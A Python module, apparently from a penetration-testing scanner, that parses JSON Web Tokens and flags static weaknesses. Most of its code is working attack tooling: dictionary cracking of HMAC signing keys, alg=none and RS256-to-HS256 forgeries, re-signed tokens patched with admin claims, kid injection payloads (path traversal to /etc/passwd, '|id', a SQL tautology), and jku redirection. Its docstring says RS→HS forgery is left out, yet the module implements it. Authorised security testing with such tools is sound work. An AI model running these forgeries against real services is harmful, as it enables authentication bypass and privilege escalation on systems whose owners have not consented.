"""JWT 工具链（CP-4 · 4.2）：解析 / 弱点识别 / 伪造样本 / 弱密钥离线破解。

只做**验证性**能力：
- 解析 token 结构与声明；
- 识别 alg=none、kid 注入字符、jku/x5u 外部 JWKS、无 exp / 超长 exp 等静态弱点；
- 用内置小字典做 HS256/384/512 弱密钥离线碰撞（不联网、不限速）；
- 生成 alg=none / 弱密钥重签 / 声明篡改三类"验证用" token，交给分支执行器发请求，
  由服务端真实响应判定，不在此模块内下结论。

不做的事：不实现 RS256->HS256 公钥混淆的"注入"（需要目标公钥，属于利用链），
只在 header 里识别 `jku`/`x5u`/`kid` 的可疑取值并登记为攻击面。
"""
from __future__ import annotations

import base64
import binascii
import hashlib
import hmac
import json
import re
import time
from dataclasses import dataclass
from typing import Any, Iterable, Mapping, Optional

#: 内置弱密钥字典（按常见程度排序）。用户可追加，但默认集必须小且快。
DEFAULT_WEAK_KEYS: tuple[str, ...] = (
    # 通用弱口令
    "secret", "password", "123456", "12345678", "123456789", "1234567890",
    "admin", "admin123", "administrator", "root", "toor", "guest", "test",
    "test123", "test1234", "qwerty", "qwerty123", "letmein", "welcome",
    "changeme", "changeit", "default", "passw0rd", "password1", "password123",
    "p@ssw0rd", "iloveyou", "monkey", "dragon", "sunshine", "princess",
    # 框架/库默认
    "jwt", "jwtsecret", "jwt-secret", "jwt_secret", "jwtkey", "jwt-key",
    "secretkey", "secret-key", "secret_key", "mysecret", "my-secret",
    "supersecret", "super-secret", "s3cr3t", "s3cret", "hmac", "hs256",
    "your-256-bit-secret", "your_jwt_secret", "signature", "signingkey",
    "signing-key", "private", "privatekey", "private-key", "public",
    "token", "tokenkey", "token-key", "auth", "authkey", "auth-key",
    "session", "sessionkey", "session-key", "cookie", "cookiekey",
    # 产品/项目
    "sentinel", "sentinel-x", "sentinelx", "deepseek", "openai", "django",
    "flask", "spring", "springboot", "express", "koa", "laravel", "rails",
    "node", "nodejs", "python", "java", "golang", "php", "aspnet",
    # 环境/占位
    "dev", "develop", "development", "prod", "production", "stage", "staging",
    "local", "localhost", "demo", "example", "sample", "placeholder",
    "your-secret", "your_secret", "your-secret-key", "replace-me", "changeme123",
    # 数字/年份
    "000000", "111111", "888888", "666666", "123123", "112233", "abc123",
    "abc123456", "a123456", "123qwe", "qwe123", "1q2w3e4r", "zxcvbnm",
    "2023", "2024", "2025", "2026", "2020", "2019", "2018",
    # 常见拼接
    "admin@123", "admin123456", "root123", "root@123", "test@123",
    "P@ssw0rd!", "Passw0rd!", "Secret123", "secret123", "Secret@123",
)

#: JWT 结构匹配：三段 base64url，头两段以 eyJ 开头（{"）。
_JWT_RE = re.compile(r"eyJ[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]*")

#: 认证失败的常见响应特征（用于 judge 阶段，不在本模块判定）。
AUTH_FAILURE_MARKERS = (
    "invalid token", "token invalid", "token expired", "expired token",
    "signature verification", "invalid signature", "unauthorized", "not authenticated",
    "authentication failed", "invalid jwt", "jwt expired", "invalid_grant",
)

#: 可提权的声明名（命中只作为攻击面线索）。
PRIVILEGE_CLAIMS = ("role", "roles", "is_admin", "isadmin", "admin", "scope", "scopes",
                    "permissions", "authorities", "groups", "user_type", "usertype")


class JwtError(ValueError):
    """token 结构非法。"""


def b64url_encode(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).decode("ascii").rstrip("=")


def b64url_decode(text: str) -> bytes:
    if not isinstance(text, str):
        raise JwtError("段必须是字符串")
    pad = "=" * (-len(text) % 4)
    try:
        return base64.urlsafe_b64decode(text + pad)
    except (binascii.Error, ValueError) as exc:  # noqa: PERF203
        raise JwtError(f"base64url 解码失败: {exc}") from exc


@dataclass
class JwtParts:
    raw: str
    header: dict[str, Any]
    claims: dict[str, Any]
    signature_b64: str
    header_b64: str
    claims_b64: str

    @property
    def signing_input(self) -> str:
        return f"{self.header_b64}.{self.claims_b64}"

    @property
    def alg(self) -> str:
        return str(self.header.get("alg") or "")

    @property
    def kid(self) -> Optional[str]:
        v = self.header.get("kid")
        return str(v) if v is not None else None


def looks_like_jwt(text: Any) -> bool:
    return bool(isinstance(text, str) and _JWT_RE.search(text))


def find_jwts(text: Any) -> list[str]:
    """从任意文本（请求头/响应体/日志）里提取候选 JWT，去重保序。"""
    if not isinstance(text, str):
        return []
    seen: list[str] = []
    for m in _JWT_RE.finditer(text):
        tok = m.group(0)
        if tok not in seen:
            seen.append(tok)
    return seen


def parse(token: str) -> JwtParts:
    if not isinstance(token, str) or token.count(".") != 2:
        raise JwtError("JWT 必须是三段式 a.b.c")
    h64, c64, s64 = token.split(".")
    try:
        # json.loads 直接吃 bytes 会抛 UnicodeDecodeError（也是 ValueError），
        # 先显式按 utf-8 容错解码，保证任何垃圾输入都收敛成 JwtError。
        header = json.loads(b64url_decode(h64).decode("utf-8", "replace") or "{}")
        claims = json.loads(b64url_decode(c64).decode("utf-8", "replace") or "{}")
    except (JwtError, ValueError) as exc:
        raise JwtError(f"JWT 载荷不是合法 JSON: {exc}") from exc
    if not isinstance(header, dict) or not isinstance(claims, dict):
        raise JwtError("JWT header/claims 必须是 JSON 对象")
    return JwtParts(token, header, claims, s64, h64, c64)


def _encode_segment(obj: Mapping[str, Any]) -> str:
    return b64url_encode(json.dumps(obj, separators=(",", ":"), ensure_ascii=False).encode("utf-8"))


def sign_hmac(signing_input: str, key: str | bytes, alg: str = "HS256") -> str:
    digest = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}.get(alg.upper())
    if digest is None:
        raise JwtError(f"不支持的 HMAC 算法: {alg}")
    raw_key = key.encode("utf-8") if isinstance(key, str) else key
    return b64url_encode(hmac.new(raw_key, signing_input.encode("ascii"), digest).digest())


def forge_alg_none(token: str, claims_patch: Optional[Mapping[str, Any]] = None) -> str:
    """生成 alg=none 的无签名 token（声明可篡改）。"""
    parts = parse(token)
    header = {**parts.header, "alg": "none"}
    claims = {**parts.claims, **(dict(claims_patch or {}))}
    return f"{_encode_segment(header)}.{_encode_segment(claims)}."


def forge_hmac(token: str, key: str, *, alg: str = "HS256",
               claims_patch: Optional[Mapping[str, Any]] = None) -> str:
    """用给定密钥按 HS 算法重签（保留原声明，可覆盖）。"""
    parts = parse(token)
    header = {**parts.header, "alg": alg}
    claims = {**parts.claims, **(dict(claims_patch or {}))}
    signing_input = f"{_encode_segment(header)}.{_encode_segment(claims)}"
    return f"{signing_input}.{sign_hmac(signing_input, key, alg)}"


def forge_rs_hs(token: str, public_key: str | bytes, *,
                claims_patch: Optional[Mapping[str, Any]] = None) -> str:
    """RS256→HS256 算法混淆：用公钥内容作为 HMAC 密钥重签。

    服务端若只校验"签名算法来自 token 头"且用同一密钥材料验证，会错误接受。
    需要目标公钥（PEM 或裸 key），由调用方提供。
    """
    parts = parse(token)
    pem = public_key.encode("utf-8") if isinstance(public_key, str) else bytes(public_key)
    header = {**parts.header, "alg": "HS256"}
    claims = {**parts.claims, **(dict(claims_patch or {}))}
    signing_input = f"{_encode_segment(header)}.{_encode_segment(claims)}"
    signature = b64url_encode(
        hmac.new(pem, signing_input.encode("ascii"), hashlib.sha256).digest()
    )
    return f"{signing_input}.{signature}"


#: kid 注入常用取值：路径穿越、空字节、SQL/命令拼接、空 kid
KID_PAYLOADS: tuple[str, ...] = (
    "../../../../../../dev/null",
    "../../../../etc/passwd",
    "..%2f..%2f..%2fdev%2fnull",
    "/dev/null",
    "|id",
    "' OR '1'='1",
    "",
)


def forge_kid(token: str, kid: str, *, key: Optional[str] = None,
              claims_patch: Optional[Mapping[str, Any]] = None) -> str:
    """改写 kid（可选弱密钥重签）：用于验证 kid 是否参与签名校验/文件解析。"""
    parts = parse(token)
    header = {**parts.header, "kid": kid}
    claims = {**parts.claims, **(dict(claims_patch or {}))}
    if key:
        header["alg"] = "HS256"
    else:
        header["alg"] = "none"
    signing_input = f"{_encode_segment(header)}.{_encode_segment(claims)}"
    signature = sign_hmac(signing_input, key, "HS256") if key else ""
    return f"{signing_input}.{signature}"


def forge_jku(token: str, jku_url: str, *, key: Optional[str] = None,
              claims_patch: Optional[Mapping[str, Any]] = None) -> str:
    """把 header.jku 指向外部 JWKS（用于验证服务端是否信任 token 自带 jku）。"""
    parts = parse(token)
    header = {**parts.header, "jku": jku_url}
    claims = {**parts.claims, **(dict(claims_patch or {}))}
    header["alg"] = "HS256" if key else "none"
    signing_input = f"{_encode_segment(header)}.{_encode_segment(claims)}"
    signature = sign_hmac(signing_input, key, "HS256") if key else ""
    return f"{signing_input}.{signature}"


def crack_weak_key(token: str, keys: Optional[Iterable[str]] = None,
                   *, algorithms: Iterable[str] = ("HS256", "HS384", "HS512")) -> Optional[str]:
    """离线碰撞弱密钥；命中返回密钥，未命中返回 None（不联网、不爆破）。"""
    try:
        parts = parse(token)
    except JwtError:
        return None
    candidates = list(keys if keys is not None else DEFAULT_WEAK_KEYS)
    algs = [a for a in algorithms if a in ("HS256", "HS384", "HS512")]
    # token 自带的 alg 优先；不足三种也尝试，覆盖"服务端接受别的 alg"的面
    if parts.alg and parts.alg.upper() not in algs and parts.alg.upper().startswith("HS"):
        algs = [parts.alg.upper(), *algs]
    signature = parts.signature_b64
    if not signature:
        return None
    for key in candidates:
        for alg in algs:
            try:
                expected = sign_hmac(parts.signing_input, key, alg)
            except JwtError:
                continue
            if hmac.compare_digest(expected, signature):
                return key
    return None


def _issue(issue_id: str, severity: str, title: str, detail: str) -> dict[str, str]:
    return {"id": issue_id, "severity": severity, "title": title, "detail": detail}


def _claims_epoch(claims: Mapping[str, Any], name: str) -> Optional[int]:
    try:
        v = claims.get(name)
        return int(v) if v is not None else None
    except (TypeError, ValueError):
        return None


def analyze(token: str, *, weak_keys: Optional[Iterable[str]] = None,
            now: Optional[float] = None,
            public_key: Optional[str | bytes] = None,
            jku_url: Optional[str] = None) -> dict[str, Any]:
    """静态分析一个 JWT，返回结构化结果（不发起任何请求）。"""
    try:
        parts = parse(token)
    except JwtError as exc:
        return {"valid": False, "error": str(exc), "issues": [], "forged": {}}

    current = int(now if now is not None else time.time())
    issues: list[dict[str, str]] = []
    alg = parts.alg or "none"
    header, claims = parts.header, parts.claims

    if alg.lower() == "none":
        issues.append(_issue("alg-none", "critical", "alg=none 无签名 token",
                             "token 头部声明 alg=none，若服务端接受即完全绕过签名校验"))
    elif alg.upper().startswith("HS"):
        weak = crack_weak_key(token, weak_keys)
        if weak:
            issues.append(_issue("weak-hmac-key", "critical", f"{alg} 弱密钥",
                                 f"离线碰撞命中弱密钥 {weak!r}，可任意重签 token"))
    elif alg.upper().startswith("RS") or alg.upper().startswith("ES"):
        if not parts.signature_b64:
            issues.append(_issue("empty-signature", "high", "非对称算法但签名为空",
                                 f"alg={alg} 却没有签名段，检查服务端是否强制验签"))
        issues.append(_issue("asymmetric-algo", "medium", "非对称签名算法",
                             f"alg={alg}；若服务端未固定算法，可尝试 RS→HS 公钥混淆（需要公钥）"))

    kid = parts.kid
    if kid and any(ch in kid for ch in ("..", "/", "\\", "|", "\x00")):
        issues.append(_issue("kid-injection", "high", "kid 含路径/注入字符",
                             f"kid={kid!r} 可用于路径穿越或 SQL 拼接"))

    for key in ("jku", "x5u", "jwk"):
        if header.get(key):
            issues.append(_issue(f"{key}-external", "high", f"header 含外部 {key}",
                                 f"{key}={str(header.get(key))[:120]!r}，可能被指向攻击者 JWKS"))

    exp = _claims_epoch(claims, "exp")
    if exp is None:
        issues.append(_issue("no-exp", "medium", "token 无过期时间",
                             "缺少 exp 声明，泄露后长期有效"))
    elif exp < current:
        issues.append(_issue("expired", "info", "token 已过期",
                             f"exp={exp} 早于当前时间 {current}"))
    elif exp - current > 365 * 86400:
        issues.append(_issue("long-exp", "low", "token 有效期超过 1 年",
                             f"exp 距今约 {(exp - current) // 86400} 天"))

    present_priv = [c for c in PRIVILEGE_CLAIMS if c in claims]
    if present_priv:
        issues.append(_issue("privilege-claims", "info", "token 内含权限声明",
                             "出现在 token 中的权限声明：" + ", ".join(present_priv)
                             + "（篡改后是否生效需服务端验证）"))

    pii = [c for c in ("email", "phone", "mobile", "idcard", "id_card", "ssn") if c in claims]
    if pii:
        issues.append(_issue("pii-in-token", "low", "token 内含个人信息声明",
                             "声明：" + ", ".join(pii)))

    forged: dict[str, str] = {}
    try:
        forged["alg_none"] = forge_alg_none(token)
    except JwtError:
        pass
    weak = crack_weak_key(token, weak_keys)
    if weak:
        forged["hs256_weak_key"] = forge_hmac(token, weak)
        forged["hs256_privileged"] = forge_hmac(
            token, weak, claims_patch={"role": "admin", "is_admin": True, "scope": "admin"}
        )
    if public_key:
        try:
            forged["rs_hs"] = forge_rs_hs(token, public_key)
        except JwtError:
            pass
    if kid:
        try:
            forged["kid_traversal"] = forge_kid(token, KID_PAYLOADS[0], key=weak)
            forged["kid_empty"] = forge_kid(token, "", key=weak)
        except JwtError:
            pass
    if jku_url:
        try:
            forged["jku_inject"] = forge_jku(token, jku_url, key=weak)
        except JwtError:
            pass

    severity_rank = {"critical": 4, "high": 3, "medium": 2, "low": 1, "info": 0}
    worst = max((severity_rank.get(i["severity"], 0) for i in issues), default=0)
    return {
        "valid": True,
        "alg": alg,
        "typ": header.get("typ"),
        "kid": kid,
        "header": header,
        "claims": claims,
        "signature_len": len(parts.signature_b64),
        "has_exp": exp is not None,
        "expired": exp is not None and exp < current,
        "weak_key": weak,
        "issues": issues,
        "worst_severity": {4: "critical", 3: "high", 2: "medium", 1: "low"}.get(worst, "info"),
        "forged": forged,
        "auth_failure_markers": list(AUTH_FAILURE_MARKERS),
    }


def build_verification_headers(token: str, *, header_name: str = "Authorization",
                              scheme: str = "Bearer") -> dict[str, str]:
    value = f"{scheme} {token}".strip() if scheme else token
    return {header_name: value}
